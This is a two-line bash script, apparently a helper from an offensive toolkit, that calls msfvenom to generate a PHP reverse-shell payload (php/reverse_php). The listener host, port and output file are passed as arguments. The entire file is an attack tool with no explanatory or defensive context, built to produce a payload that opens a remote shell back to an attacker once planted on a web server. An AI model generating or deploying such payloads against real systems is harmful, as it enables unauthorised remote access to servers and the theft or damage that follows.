#!/bin/bash

msfvenom -p php/reverse_php LHOST=$1 LPORT=$2 -o $3